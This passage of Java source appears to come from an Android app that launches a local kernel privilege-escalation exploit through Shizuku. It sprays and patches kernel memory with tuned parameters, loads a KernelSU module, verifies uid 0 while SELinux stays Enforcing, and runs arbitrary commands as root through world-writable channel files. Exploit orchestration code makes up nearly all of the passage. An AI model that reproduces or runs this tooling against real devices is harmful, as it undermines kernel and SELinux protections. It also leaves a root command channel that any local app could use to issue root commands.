                String release = shellKernelRelease();
                String kmi = Ko_symsBuilder.kmiFromRelease(release);
                if (kmi == null) {
                    throw new java.io.IOException("cannot derive KMI from kernel release: "
                            + release);
                }
                if (!cand.kmis.contains(kmi)) {
                    throw new java.io.IOException("manager " + mgr.packageName
                            + " does not embed " + kmi + "_kernelsu.ko (has "
                            + join(cand.kmis, ",") + ")");
                }
                if ("late-load".equals(ksudMode) && !cand.lateLoad) {
                    throw new java.io.IOException("manager " + mgr.packageName
                            + " has no late-load support; use ksud mode finit_module or "
                            + "choose another manager");
                }
                append("[*] manager: " + mgr.displayName + " pkg=" + mgr.packageName
                        + (mgr.version.isEmpty() ? "" : " ver=" + mgr.version)
                        + " kmi=" + kmi
                        + " release=" + release);
                byte[] lib = cand.loadPayload();
                if (lib == null || lib.length == 0) {
                    throw new java.io.IOException("cannot read libksud payload from "
                            + mgr.packageName);
                }
                append("[*] libksud source: " + (cand.nativePath != null
                        ? cand.nativePath : cand.apkPath + "!/" + cand.libEntry)
                        + " size=" + lib.length);
                ShizukuShell.pushBytes(lib, LIBKSUD_DEV, 0755, this::append);
                // Pass the selected manager package to ksu_boot.c through
                // the shell user (untrusted_app cannot write /data/local/tmp).
                ShizukuShell.pushBytes((mgr.packageName + "\n").getBytes(StandardCharsets.UTF_8),
                        "/data/local/tmp/ksu-pkg.txt", 0644, this::append);

                ShizukuShell.Result clean = ShizukuShell.sh(
                        "rm -f " + KO_DEV + " " + KO_PATCHED_DEV + " " + SYMS_DYN_DEV,
                        10000, null);
                if (clean.channelDead || clean.timedOut || clean.code != 0) {
                    throw new java.io.IOException("cannot clear stale module files: "
                            + clean.code + " " + clean.error + " " + clean.stderr.trim());
                }

                String koAsset = kmi + "_kernelsu.ko";
                append("[*] extracting " + koAsset + " from installed libksud.so...");
                ShizukuShell.Result ex = ShizukuShell.exec(
                        new String[]{LIBKSUD_DEV, "debug", "extract-binary", koAsset, KO_DEV},
                        WORK, null, 30000, this::append);
                if (ex.channelDead || ex.timedOut || ex.code != 0) {
                    throw new java.io.IOException("libksud extract-binary failed: code="
                            + ex.code + " dead=" + ex.channelDead + " timeout=" + ex.timedOut
                            + " error=" + ex.error + " stderr=" + ex.stderr.trim());
                }
                long koSize = remoteFileSize(KO_DEV);
                if (koSize <= 64) {
                    throw new java.io.IOException("extracted " + KO_DEV
                            + " is missing or too small (size=" + koSize + ")");
                }
                append("[+] extracted " + KO_DEV + " size=" + koSize);

                append("[*] reading extracted kernelsu.ko for dynamic symbol resolution...");
                ShizukuShell.Result b64 = ShizukuShell.exec(
                        new String[]{"/system/bin/sh", "-c", "base64 " + KO_DEV},
                        null, null, 90000, null);
                if (b64.channelDead || b64.timedOut || b64.code != 0) {
                    throw new java.io.IOException("could not read extracted kernelsu.ko: code="
                            + b64.code + " dead=" + b64.channelDead + " timeout=" + b64.timedOut
                            + " error=" + b64.error + " stderr=" + b64.stderr.trim());
                }
                byte[] koBytes;
                try {
                    koBytes = java.util.Base64.getMimeDecoder().decode(b64.stdout);
                } catch (Throwable t) {
                    throw new java.io.IOException("base64 decode of extracted kernelsu.ko failed: "
                            + t);
                }
                if (koBytes.length != koSize) {
                    throw new java.io.IOException("extracted kernelsu.ko size mismatch: remote="
                            + koSize + " local=" + koBytes.length);
                }
                if (koBytes.length < 64 || koBytes[0] != 0x7f || koBytes[1] != 'E'
                        || koBytes[2] != 'L' || koBytes[3] != 'F') {
                    throw new java.io.IOException("extracted kernelsu.ko is not an ELF file");
                }

                Ko_symsBuilder.Result symResult = null;
                try {
                    symResult = Ko_symsBuilder.build(context, koBytes, kmi, release);
                } catch (Throwable t) {
                    append("[!] dynamic ko-syms failed: " + t);
                }
                if (symResult != null) {
                    for (String line : symResult.logs) append(line);
                    if (symResult.missingCount > 0) {
                        append("[X] missing kernel symbols for " + mgr.packageName
                                + " (" + symResult.missingCount + "): "
                                + summarizeNames(symResult.missingNames, 40));
                        throw new java.io.IOException("missing kernel symbols for "
                                + mgr.displayName + " (" + symResult.missingCount
                                + "): " + summarizeNames(symResult.missingNames, 12));
                    }
                    ShizukuShell.pushBytes(
                            symResult.text.getBytes(StandardCharsets.UTF_8),
                            SYMS_DYN_DEV, 0644, this::append);
                    symsPath = SYMS_DYN_DEV;
                    append("[+] dynamic ko-syms ready: resolved="
                            + symResult.resolvedCount + " missing=0");
                } else {
                    append("[!] falling back to bundled static symbol table");
                    ShizukuShell.pushAsset(context.getAssets(),
                            "ko-syms-5.10.246-garnet-diting.txt", SYMS_STATIC_DEV, 0644,
                            this::append);
                    symsPath = SYMS_STATIC_DEV;
                }
            } else {
                ShizukuShell.pushAsset(context.getAssets(), "exp", WORK + "/exp", 0755,
                        this::append);
            }

            // Pass argv directly (no sh -c) so stored UI values cannot be
            // interpreted as shell syntax.
            java.util.ArrayList<String> argv = new java.util.ArrayList<>();
            argv.add(ksu ? WORK + "/exp-ksu" : WORK + "/exp");
            argv.add("--spread");
            argv.add(spray);
            argv.add(spread);
            argv.add("--cpu");
            argv.add(cpu);
            argv.add("--patch-delay");
            argv.add(delay);
            argv.add("--avc-mode");
            argv.add(avcMode);
            if (!sched.isEmpty()) {
                argv.add("--avc-schedule");
                argv.add(sched);
            }
            argv.add("--avc-rounds");
            argv.add(avcRounds);
            argv.add("--avc-tries");
            argv.add(avcTries);
            argv.add("--ksud-mode");
            argv.add(ksudMode);
            if (ksu) {
                argv.add("--syms");
                argv.add(symsPath);
            }
            String[] cmdArgv = argv.toArray(new String[0]);
            append("[*] exec: " + join(java.util.Arrays.asList(cmdArgv), " "));
            append("[!] If the device reboots or this log stops now, the run FAILED.");
            long timeout = ksu ? 330000L : 270000L;
            ShizukuShell.Result r = ShizukuShell.exec(
                    cmdArgv, WORK, null, timeout, this::append);

            if (r.channelDead) {
                saveLastOutput(r.all());
                append("[X] Shizuku channel died while exp was running: " + r.error);
                append("[X] Device likely rebooted/panicked. This run FAILED;"
                        + " do not retry without a clean boot.");
                writeMarker("DONE channel-dead " + now());
                return;
            }
            if (r.timedOut) {
                saveLastOutput(r.all());
                append("[X] exp did not finish within " + (timeout / 1000)
                        + "s (destroyed). Treat as FAILED; reboot before retrying.");
                writeMarker("DONE timeout " + now());
                return;
            }
            append("[*] exp exit code=" + r.code);

            PostState post = checkPostState(pf.bootId);
            dumpProofs();

            if (!post.reachable) {
                saveLastOutput(lastProofDump);
                append("[X] Cannot reach the shell after the run"
                        + (post.error.isEmpty() ? "" : " (" + post.error + ")")
                        + ". This run FAILED; reboot and verify a clean boot.");
                writeMarker("DONE unreachable " + now());
                return;
            }
            if (!post.bootSame) {
                saveLastOutput(lastProofDump);
                append("[X] boot_id changed or uptime went backwards: the device"
                        + " rebooted during the run. FAILED.");
                writeMarker("DONE rebooted " + now());
                return;
            }
            append("[*] post_enforce=" + (post.enforcing ? "Enforcing" : "NOT Enforcing"));

            boolean proofRoot;
            if (ksu) {
                proofRoot = doKsuProof();
            } else {
                proofRoot = doRootcmdProof();
            }

            if (!post.enforcing) {
                append("[!] SELinux is not Enforcing after the run. REBOOT NOW"
                        + " before any retry; a permissive leftover breaks the"
                        + " setenforce check.");
            }
            if (proofRoot && post.enforcing) {
                append("[+] SUCCESS: uid 0 proof obtained and SELinux is Enforcing.");
                append("[*] Root is memory-only and will disappear on reboot.");
                if (ksu) {
                    String pkg = managerPackage();
                    append("[*] KernelSU manager package: "
                            + (managerInstalled() ? pkg + " installed"
                            : pkg + " NOT installed"));
                }
                writeMarker("DONE success " + now());
            } else {
                append("[X] FAILED: no valid uid 0 proof"
                        + (post.enforcing ? "" : " (and SELinux is not Enforcing)") + ".");
                if (post.enforcing) {
                    append("[!] The run ended cleanly and SELinux is still Enforcing"
                            + " on the same boot; a manual retry on this boot is"
                            + " allowed (there is no automatic retry).");
                } else {
                    append("[!] Do not retry on this boot while SELinux is not"
                            + " Enforcing. Reboot, wait for boot_completed=1 and"
                            + " >= 60 s uptime, then try once.");
                }
                saveLastOutput(lastProofDump);
                String marker = "DONE failed" + (post.enforcing ? "-clean" : "-permissive")
                        + " " + now();
                if (post.enforcing && post.bootSame && !pf.bootId.isEmpty())
                    marker += " boot=" + pf.bootId;
                writeMarker(marker);
            }
        } catch (Throwable t) {
            saveLastOutput(lastProofDump);
            append("[X] Run failed with exception: " + t);
            append("[!] If the exception mentions a dead binder/process, the device"
                    + " likely rebooted. Reboot and retry once from a clean boot.");
            writeMarker("DONE exception " + now());
        }
    }

    private void ensureChannelFiles() throws Exception {
        String script = "mkdir -p " + WORK + "; "
                + "rm -f " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log; "
                + "touch " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log; "
                + "chmod 666 " + RS_CMD + " " + RS_OUT + " " + RS_STATUS
                + " /data/local/tmp/cve99491.srv.log";
        ShizukuShell.Result r = ShizukuShell.sh(script, 20000, null);
        if (r.channelDead || r.timedOut || r.code != 0) {
            throw new IllegalStateException("cannot prepare rootserver channel files: "
                    + r.code + " " + r.error + " " + r.stderr);
        }
        append("[*] rootserver channel files pre-created (0666, shell-owned).");
    }

    private PostState checkPostState(String bootBefore) {
        PostState ps = new PostState();
        ShizukuShell.Result r = ShizukuShell.sh(
                "echo '###boot'; cat /proc/sys/kernel/random/boot_id; "
                        + "echo '###up'; cut -d. -f1 /proc/uptime; "
                        + "echo '###enf'; getenforce; "
                        + "echo '###mod'; grep -i kernelsu /proc/modules 2>/dev/null || true",
                20000, null);
        ps.raw = r.stdout;
        if (r.channelDead || r.timedOut || r.code != 0) {
            ps.reachable = false;
            ps.error = "channelDead=" + r.channelDead + " timedOut=" + r.timedOut
                    + " code=" + r.code + " error=" + r.error
                    + " stderr=" + r.stderr.trim();
            append("[X] post-state query failed: " + ps.error);
            return ps;
        }
        ps.reachable = true;
        String boot = firstLine(section(ps.raw, "boot"));
        String enf = firstLine(section(ps.raw, "enf"));
        ps.enforcing = "Enforcing".equals(enf);
        ps.ksuLoaded = section(ps.raw, "mod").toLowerCase(Locale.US).contains("kernelsu");
        ps.bootSame = !boot.isEmpty() && boot.equals(bootBefore);
        append("[*] post boot=" + boot + " (before=" + bootBefore + ")"
                + " ksu_loaded=" + ps.ksuLoaded);
        return ps;
    }

    private void dumpProofs() {
        try {
            String script = "for f in " + PROOF_OUT + " " + PROOF_EXEC + " " + PROOF_SH + " "
                    + PROOF_KSU + "; do "
                    + "echo \"###file $f\"; cat \"$f\" 2>/dev/null || echo '(missing)'; done";
            if (LEGACY_ROOT_TOOLS_ENABLED) {
                script += "; echo '###srvlog'; tail -n 40 /data/local/tmp/cve99491.srv.log 2>/dev/null || true";
            }
            ShizukuShell.Result r = ShizukuShell.sh(script, 30000, null);
            if (r.channelDead || r.timedOut || r.code != 0) {
                append("[!] proof dump command issue: channelDead=" + r.channelDead
                        + " timedOut=" + r.timedOut + " code=" + r.code
                        + " error=" + r.error + " stderr=" + r.stderr.trim());
            }
            lastProofDump = r.stdout;
            append("---- proof files ----");
            for (String line : r.stdout.split("\n")) {
                append("  " + line);
            }
        } catch (Throwable t) {
            append("[X] could not read proof files: " + t);
        }
    }

    private boolean doRootcmdProof() {
        if (!LEGACY_ROOT_TOOLS_ENABLED) return false;
        if (!lastProofDump.contains("ROOTSERVER")) {
            append("[-] No ROOTSERVER proof; the rootserver did not come up."
                    + " Skipping rootcmd proof.");
            return false;
        }
        String id = runRootCommand("/system/bin/id");
        String enf = runRootCommand("/system/bin/getenforce");
        boolean root = firstLine(id).contains("uid=0(root)");
        boolean enforcing = false;
        for (String line : enf.split("\n")) {
            if (line.trim().equals("Enforcing")) { enforcing = true; break; }
        }
        if (root && enforcing) {
            append("[+] rootcmd proof: uid 0 in shell domain, SELinux Enforcing.");
        } else {
            append("[-] rootcmd proof incomplete: id0=" + root
                    + " enforcing=" + enforcing);
        }
        return root && enforcing;
    }

    private boolean doKsuProof() {
        String suId = "su -c '/system/bin/id -u' 2>&1 "
                + "|| PATH=/data/adb/ksu/bin:$PATH su -c '/system/bin/id -u' 2>&1 "
                + "|| /data/adb/ksu/bin/su -c '/system/bin/id -u' 2>&1";
        String suEnf = "su -c '/system/bin/getenforce' 2>&1 "
                + "|| PATH=/data/adb/ksu/bin:$PATH su -c '/system/bin/getenforce' 2>&1 "
                + "|| /data/adb/ksu/bin/su -c '/system/bin/getenforce' 2>&1";
        ShizukuShell.Result r = ShizukuShell.sh(
                "echo '###mod'; grep -i kernelsu /proc/modules 2>/dev/null || echo none; "
                        + "echo '###ksud'; ls -l /data/adb/ksud 2>&1; "
                        + "echo '###suid'; " + suId + "; "
                        + "echo '###suenf'; " + suEnf,
                60000, null);
        append("---- KernelSU proof ----");
        for (String line : r.stdout.split("\n")) {
            if (!line.trim().isEmpty()) append("  " + line);
        }
        if (!r.stderr.trim().isEmpty()) append("  stderr: " + r.stderr.trim());
        if (r.channelDead || r.timedOut || r.code != 0) {
            append("[X] KernelSU proof command failed: channelDead=" + r.channelDead
                    + " timedOut=" + r.timedOut + " code=" + r.code
                    + " error=" + r.error + " stderr=" + r.stderr.trim());
            return false;
        }
        boolean root = false;
        for (String line : section(r.stdout, "suid").split("\n")) {
            if (line.trim().equals("0")) { root = true; break; }
        }
        boolean enforcing = false;
        for (String line : section(r.stdout, "suenf").split("\n")) {
            if (line.trim().equals("Enforcing")) { enforcing = true; break; }
        }
        boolean module = section(r.stdout, "mod").toLowerCase(Locale.US).contains("kernelsu");
        append("[*] su_uid0=" + root + " su_enforce=" + enforcing
                + " module_loaded=" + module);
        return root && enforcing && module;
    }

    private ManagerOption selectedManagerOptionSnapshot() {
        String sel = selectedManager;
        if (sel == null) return null;
        for (ManagerOption m : managerOptions) {
            if (sel.equals(m.packageName) || sel.equals(m.name)
                    || sel.equalsIgnoreCase(m.displayName)) {
                return m;
            }
        }
        return null;
    }

    private static String summarizeNames(List<String> names, int max) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < names.size() && i < max; i++) {
            if (i > 0) sb.append(", ");
            sb.append(names.get(i));
        }
        if (names.size() > max) sb.append(", ... (+").append(names.size() - max).append(" more)");
        return sb.toString();
    }

    private boolean shizukuPermissionGranted() {
        if (!ShizukuShell.binderAlive()) return false;
        try {
            return Shizuku.checkSelfPermission() == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable t) {
            return false;
        }
    }

    private List<ManagerScanner.ShellPackage> listPackagesViaShell() {
        List<ManagerScanner.ShellPackage> empty = new ArrayList<>();
        if (!shizukuPermissionGranted()) return empty;
        ShizukuShell.Result r = ShizukuShell.sh(
                "pm list packages -f 2>/dev/null || cmd package list packages -f 2>/dev/null || true",
                30000, null);
        if (r.channelDead || r.timedOut) return empty;
        return ManagerScanner.parsePackageList(r.stdout);
    }

    private String shellKernelRelease() {
        ShizukuShell.Result r = ShizukuShell.sh("uname -r", 10000, null);
        if (!r.channelDead && !r.timedOut && r.code == 0) {
            String s = firstLine(r.stdout);
            if (!s.isEmpty()) return s;
        }
        String local = ManagerScanner.kernelRelease();
        return local == null ? "" : local;
    }

    private long remoteFileSize(String path) {
        ShizukuShell.Result r = ShizukuShell.sh(
                "stat -c %s " + path + " 2>/dev/null || wc -c < " + path + " 2>/dev/null",
                15000, null);
        if (r.channelDead || r.timedOut || r.code != 0) return -1;
        String s = firstLine(r.stdout);
        try {
            return Long.parseLong(s.trim());
        } catch (Throwable t) {
            return -1;
        }
    }

    private String managerPackage() {
        ManagerOption sel = selectedManagerOptionSnapshot();
        if (sel != null && validPkgName(sel.packageName)) return sel.packageName;
        for (ManagerOption m : managerOptions) {
            if (m.suitable && validPkgName(m.packageName)) return m.packageName;
        }
        String[] fallback = {
            "me.weishu.kernelsu", "me.weishu.kernelsu.pr",
            "com.rifsxd.ksunext", "com.resukisu.resukisu",
            "org.bakasu.bakasu", "me.yuki.fina", "com.sukisu.nova",
            "com.sukisu.ultra", "com.derq31.kernelsu",
            "com.king.kernelsu", "com.kowx712.supermanager",
            "com.ryu.kernelsu"
        };
        for (String p : fallback) {
            try {
                context.getPackageManager().getPackageInfo(p, 0);
                return p;
            } catch (Throwable ignored) {}
        }
        return fallback[0];
    }

    private boolean managerInstalled() {
        if (selectedManagerOptionSnapshot() != null) return true;
        try {
            context.getPackageManager().getPackageInfo(managerPackage(), 0);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    private static int chooseManager(List<ManagerOption> options, String saved) {
        if (options.isEmpty()) return -1;
        if (saved != null && !saved.trim().isEmpty()) {
            for (int i = 0; i < options.size(); i++) {
                ManagerOption m = options.get(i);
                if (m.suitable && ManagerScanner.matchesSaved(m, saved)) return i;
            }
        }
        // Scanner already sorts ready managers by preferred family order.
        for (int i = 0; i < options.size(); i++) {
            if (options.get(i).suitable) return i;
        }
        return 0;
    }

    /**
     * Scan installed packages for KernelSU-compatible managers on a private
     * worker; the UI is updated through onManagersChanged when it finishes.
     */
    public List<ManagerOption> refreshManagers() {
        if (!managerScanRunning.compareAndSet(false, true)) {
            managerRescanRequested.set(true);
            return managerOptions;
        }
        managerWorker.execute(new Runnable() {
            @Override
            public void run() {
                List<ManagerOption> options = managerOptions;
                try {
                    List<ManagerScanner.ShellPackage> shell = listPackagesViaShell();
                    lastScanUsedShell = !shell.isEmpty();
                    String release = null;
                    if (shizukuPermissionGranted()) {
                        String r = shellKernelRelease().trim();
                        if (!r.isEmpty()) release = r;
                    }
                    ManagerScanner.ScanResult sr = ManagerScanner.scan(context, shell,
                            release, null);
                    options = sr.options;
                    int pick;
                    synchronized (managerLock) {
                        managerCandidates = sr.candidates;
                        managerOptions = options;
                        String saved = selectedManager;
                        if (saved == null || !hasManager(options, saved)) {
                            saved = context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                                    .getString("manager", null);
                        }
                        pick = chooseManager(options, saved);
                        if (pick >= 0) {
                            ManagerOption m = options.get(pick);
                            selectedManager = m.packageName;
                            String persisted = context.getSharedPreferences(PREFS,
                                    Context.MODE_PRIVATE).getString("manager", null);
                            if (!m.packageName.equals(persisted)) {
                                context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                                        .edit().putString("manager", m.packageName).apply();
                            }
                            if (!m.packageName.equals(lastLoggedManager)) {
                                lastLoggedManager = m.packageName;
                                append("[*] Manager selected: " + m.displayName
                                        + " pkg=" + m.packageName
                                        + (m.version.isEmpty() ? "" : " ver=" + m.version)
                                        + " [" + m.status + "]");
                            }
                        } else {
                            selectedManager = null;
                            lastLoggedManager = null;
                            append("[!] No KernelSU-compatible manager found. Install one"
                                    + " (KernelSU, KernelSU-Next, ReSukiSU, FinaSU, Nova, ...)"
                                    + " and reopen the app to rescan.");
                        }
                    }
                    notifyManagers(options, Math.max(pick, 0));
                } catch (Throwable t) {
                    append("[X] manager scan failed: " + t);
                    notifyManagers(options, 0);
                } finally {
                    managerScanRunning.set(false);
                    if (managerRescanRequested.getAndSet(false)) {
                        refreshManagers();
                    }
                }
            }
        });
        return managerOptions;
    }

    private static boolean hasManager(List<ManagerOption> options, String saved) {
        if (saved == null || saved.trim().isEmpty()) return false;
        for (ManagerOption m : options) {
            if (m.suitable && ManagerScanner.matchesSaved(m, saved)) return true;
        }
        return false;
    }

    private void notifyManagers(final List<ManagerOption> options, final int selectedIndex) {
        runOnMain(new Runnable() {
            @Override
            public void run() {
                int index = selectedIndex;
                synchronized (managerLock) {
                    String sel = selectedManager;
                    if (sel != null) {
                        for (int i = 0; i < options.size(); i++) {
                            if (sel.equals(options.get(i).packageName)) {
                                index = i;
                                break;
                            }
                        }
                    }
                }
                if (options.isEmpty()) {
                    index = 0;
                } else if (index < 0 || index >= options.size()) {
                    index = 0;
                }
                if (listener != null) listener.onManagersChanged(options, index);
            }
        });
    }

    public void selectManager(int index) {
        ManagerOption m;
        synchronized (managerLock) {
            List<ManagerOption> options = managerOptions;
            if (index < 0 || index >= options.size()) return;
            m = options.get(index);
            if (m.packageName.equals(selectedManager)) return;
            selectedManager = m.packageName;
            lastLoggedManager = m.packageName;
            context.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                    .edit().putString("manager", selectedManager).apply();
        }
        append("[*] Manager changed: " + m.displayName + " pkg=" + m.packageName
                + " [" + m.status + "]");
    }

    /** Open the currently selected root manager app from the Root manager card. */
    public void openSelectedManager() {
        ManagerOption sel = selectedManagerOptionSnapshot();
        if (sel == null || !validPkgName(sel.packageName)) {
            toast("No root manager selected");
            return;
        }
        final String pkg = sel.packageName;
        Intent launch = context.getPackageManager().getLaunchIntentForPackage(pkg);
        if (launch == null) {
            append("[!] Open manager: no launch activity for " + pkg);
            toast("Cannot open manager: " + pkg);
            return;
        }
        launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        try {
            context.startActivity(launch);
            append("[*] Opened manager: " + sel.displayName + " pkg=" + pkg);
        } catch (Throwable t) {
            append("[X] Open manager failed for " + pkg + ": " + t);
            toast("Cannot open manager: " + pkg);
        }
    }

    // -------------------------------------------------------------- rootcmd

    public void submitRootCommand(String raw) {
        if (!LEGACY_ROOT_TOOLS_ENABLED) {
            toast("Run root cmd is disabled");
            return;
        }
        final String cmd = raw == null ? "" : raw.trim();
        if (cmd.isEmpty()) return;
        final int len = cmd.getBytes(StandardCharsets.UTF_8).length;
        if (len > 500) {
            append("[X] rootcmd rejected: command is " + len
                    + " bytes (max 500).");
            toast("Command too long (max 500 bytes)");
            return;
        }
        runInBackground("rootcmd", new Runnable() {
            @Override
            public void run() {
                runRootCommand(cmd);
            }
        });
    }

    private String runRootCommand(String command) {
        append("[*] rootcmd: " + command);
        try {
            int len = command.getBytes(StandardCharsets.UTF_8).length;
            if (len > 500) {
                append("[X] rootcmd rejected: command is " + len
                        + " bytes (max 500).");
                return "";
            }
            ShizukuShell.Result c = ShizukuShell.sh(
                    ": > " + RS_OUT + "; : > " + RS_STATUS, 10000, null);
            if (c.channelDead || c.timedOut || c.code != 0) {
                append("[X] could not clear rootcmd files: channelDead="
                        + c.channelDead + " timedOut=" + c.timedOut
                        + " code=" + c.code + " error=" + c.error
                        + " stderr=" + c.stderr.trim());
                return "";
            }

            byte[] payload = (command + "\n").getBytes(StandardCharsets.UTF_8);
            ShizukuShell.Result w = ShizukuShell.exec(
                    new String[]{"/system/bin/sh", "-c", "cat > " + RS_CMD},
                    null, payload, 15000, null);
            if (w.channelDead || w.timedOut || w.code != 0) {
                append("[X] could not write root command: code=" + w.code
                        + " timedOut=" + w.timedOut + " channelDead=" + w.channelDead
                        + " error=" + w.error + " stderr=" + w.stderr.trim());
                return "";
            }

            ShizukuShell.Result r = ShizukuShell.sh(
                    "i=0; while [ ! -s " + RS_STATUS + " ] && [ $i -lt 200 ]; do "
                            + "sleep 0.1; i=$((i+1)); done; "
                            + "echo '###out'; cat " + RS_OUT + " 2>/dev/null; "
                            + "echo '###status'; cat " + RS_STATUS + " 2>/dev/null",
                    30000, null);
            if (r.channelDead || r.timedOut || r.code != 0) {
                append("[X] rootcmd wait failed: channelDead=" + r.channelDead
                        + " timedOut=" + r.timedOut + " code=" + r.code
                        + " error=" + r.error + " stderr=" + r.stderr.trim());
                return "";
            }
            String status = section(r.stdout, "status");
            String out = section(r.stdout, "out");
            for (String line : r.stdout.split("\n")) {
                if (!line.trim().isEmpty()) append("  " + line);
            }
            if (status.isEmpty()) {
                append("[!] rootserver did not answer (not running, or command failed).");
            }
            return out;
        } catch (Throwable t) {
            append("[X] rootcmd failed: " + t);
            return "";
        }
    }

    private void sendQuit() {
        append("[*] sending quit to rootserver");
        try {
            ShizukuShell.Result c = ShizukuShell.sh(": > " + RS_STATUS, 10000, null);
            if (c.channelDead || c.timedOut || c.code != 0) {
                append("[X] could not clear rootserver status: channelDead="
                        + c.channelDead + " timedOut=" + c.timedOut
                        + " code=" + c.code + " error=" + c.error
                        + " stderr=" + c.stderr.trim());
            }
            ShizukuShell.Result w = ShizukuShell.exec(
                    new String[]{"/system/bin/sh", "-c", "cat > " + RS_CMD},
                    null, "quit\n".getBytes(StandardCharsets.UTF_8), 15000, null);
            if (w.channelDead || w.timedOut || w.code != 0) {
                append("[X] quit write failed: code=" + w.code
                        + " timedOut=" + w.timedOut + " channelDead=" + w.channelDead
                        + " error=" + w.error + " stderr=" + w.stderr.trim());
            } else {
                append("[*] quit sent; the rootserver exits without a status file.");
            }
        } catch (Throwable t) {
            append("[X] quit failed: " + t);
        }
    }

    // -------------------------------------------------------------- markers

    private File markerFile() {
        return new File(context.getFilesDir(), "last_run.txt");
    }

    private void writeMarker(String text) {
        try {
            FileOutputStream out = new FileOutputStream(markerFile());
            try {
                out.write(text.getBytes(StandardCharsets.UTF_8));
            } finally {
                out.close();
            }
        } catch (Throwable t) {
            append("[!] could not write last_run marker: " + t);
        }
    }

    private static String readBootIdNow() {
        FileInputStream in = null;
        try {
            in = new FileInputStream("/proc/sys/kernel/random/boot_id");
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[128];
            int n;
            while ((n = in.read(buf)) != -1) {
                out.write(buf, 0, n);
                if (out.size() > 256) break;
            }
            String s = new String(out.toByteArray(), StandardCharsets.UTF_8).trim();
            int nl = s.indexOf('\n');
            if (nl >= 0) s = s.substring(0, nl).trim();
            return s;
        } catch (Throwable ignored) {
            return "";
        } finally {
            if (in != null) {
                try {
                    in.close();
                } catch (Throwable ignored) {
                }
            }
        }
    }

    private static String markerBootId(String marker) {
        int i = marker.indexOf(" boot=");
        if (i < 0) return "";
        int start = i + " boot=".length();
        int end = start;
        while (end < marker.length()) {
            char c = marker.charAt(end);
            if (c == ' ' || c == '\t' || c == '\n' || c == '\r') break;
            end++;
        }
        return marker.substring(start, end).trim();
    }

    private void checkPreviousRun() {
        File f = markerFile();
        if (!f.isFile()) return;
        String text = "";
        try {
            FileInputStream in = new FileInputStream(f);
            try {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[1024];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                text = new String(out.toByteArray(), StandardCharsets.UTF_8).trim();
            } finally {
                in.close();
            }
        } catch (Throwable ignored) {
        }
        if (text.startsWith("STARTED")) {
            append("[!] The previous run did not finish (" + text + ").");
            append("[!] The device may have panicked/rebooted, or the app was killed.");
            append("[!] Treat that attempt as FAILED. Reboot and wait for a settled"
                    + " boot before trying again.");
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        } else if (text.startsWith("DONE success")) {
            append("[*] last completed run: " + text);
        } else if (text.startsWith("DONE failed-clean")) {
            append("[!] The previous run ended without success: " + text);
            String markerBoot = markerBootId(text);
            String currentBoot = readBootIdNow();
            if (!markerBoot.isEmpty() && !currentBoot.isEmpty()) {
                if (markerBoot.equals(currentBoot)) {
                    append("[!] It ended cleanly with SELinux still Enforcing on the"
                            + " same boot (" + markerBoot + "); a manual retry on this"
                            + " boot is allowed. Reboot if SELinux is not Enforcing or"
                            + " the device is not stable.");
                } else {
                    append("[!] That clean failure was on a previous boot ("
                            + markerBoot + "); the current boot is " + currentBoot + ".");
                    append("[!] The old attempt is historical. Retry only after the"
                            + " normal preflight passes on this boot (SELinux"
                            + " Enforcing, uptime >= 60s); reboot if the current boot"
                            + " is not stable.");
                }
            } else if (!markerBoot.isEmpty()) {
                append("[!] That clean failure was recorded for boot " + markerBoot
                        + " with SELinux Enforcing, but the current boot_id could not"
                        + " be read here.");
                append("[!] The Run preflight will verify the current boot, SELinux"
                        + " and uptime before any retry; reboot if SELinux is not"
                        + " Enforcing or the device is not stable.");
            } else {
                append("[!] The marker has no boot_id (older app version), so the"
                        + " same-boot claim cannot be verified.");
                append("[!] The Run preflight will verify the current boot, SELinux"
                        + " and uptime before any retry; reboot first if SELinux is"
                        + " not Enforcing or the device is not stable.");
            }
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        } else if (text.startsWith("DONE aborted-preflight")
                || text.startsWith("DONE invalid-params")) {
            append("[!] The previous run did not start or had invalid params: " + text);
            append("[!] Fix the issue and retry; reboot first if SELinux is not"
                    + " Enforcing or the device panicked/rebooted.");
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        } else if (text.startsWith("DONE")) {
            append("[!] The previous run did not end cleanly: " + text);
            append("[!] Treat that attempt as FAILED. Reboot and wait for a settled"
                    + " boot (SELinux Enforcing, uptime >= 60 s) before retrying.");
            appendLastOutput();
            writeMarker("ACKNOWLEDGED " + now());
        }
    }

    /** Last exploit stdout captured before the Shizuku channel died. */
    private File lastOutputFile() {
        return new File(context.getFilesDir(), "exp_last.log");
    }

    private void saveLastOutput(String text) {
        if (text == null || text.isEmpty()) return;
        try {
            FileOutputStream out = new FileOutputStream(lastOutputFile());
            try {
                byte[] b = text.getBytes(StandardCharsets.UTF_8);
                int start = Math.max(0, b.length - 200_000);
                out.write(b, start, b.length - start);
            } finally {
                out.close();
            }
        } catch (Throwable ignored) {
        }
    }

    private String readLastOutput() {
        File f = lastOutputFile();
        if (!f.isFile()) return "";
        try {
            FileInputStream in = new FileInputStream(f);
            try {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[8192];
                int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                return new String(out.toByteArray(), StandardCharsets.UTF_8);
            } finally {
                in.close();
            }
        } catch (Throwable t) {
            return "";
        }
    }

    private void appendLastOutput() {
        String last = readLastOutput();
        if (last.isEmpty()) return;
        String[] lines = last.split("\n");
        int from = Math.max(0, lines.length - 40);
        append("---- last captured exploit output (tail) ----");
        for (int i = from; i < lines.length; i++) {
            if (!lines[i].trim().isEmpty()) append("  " + lines[i]);
        }
    }

    private static String now() {
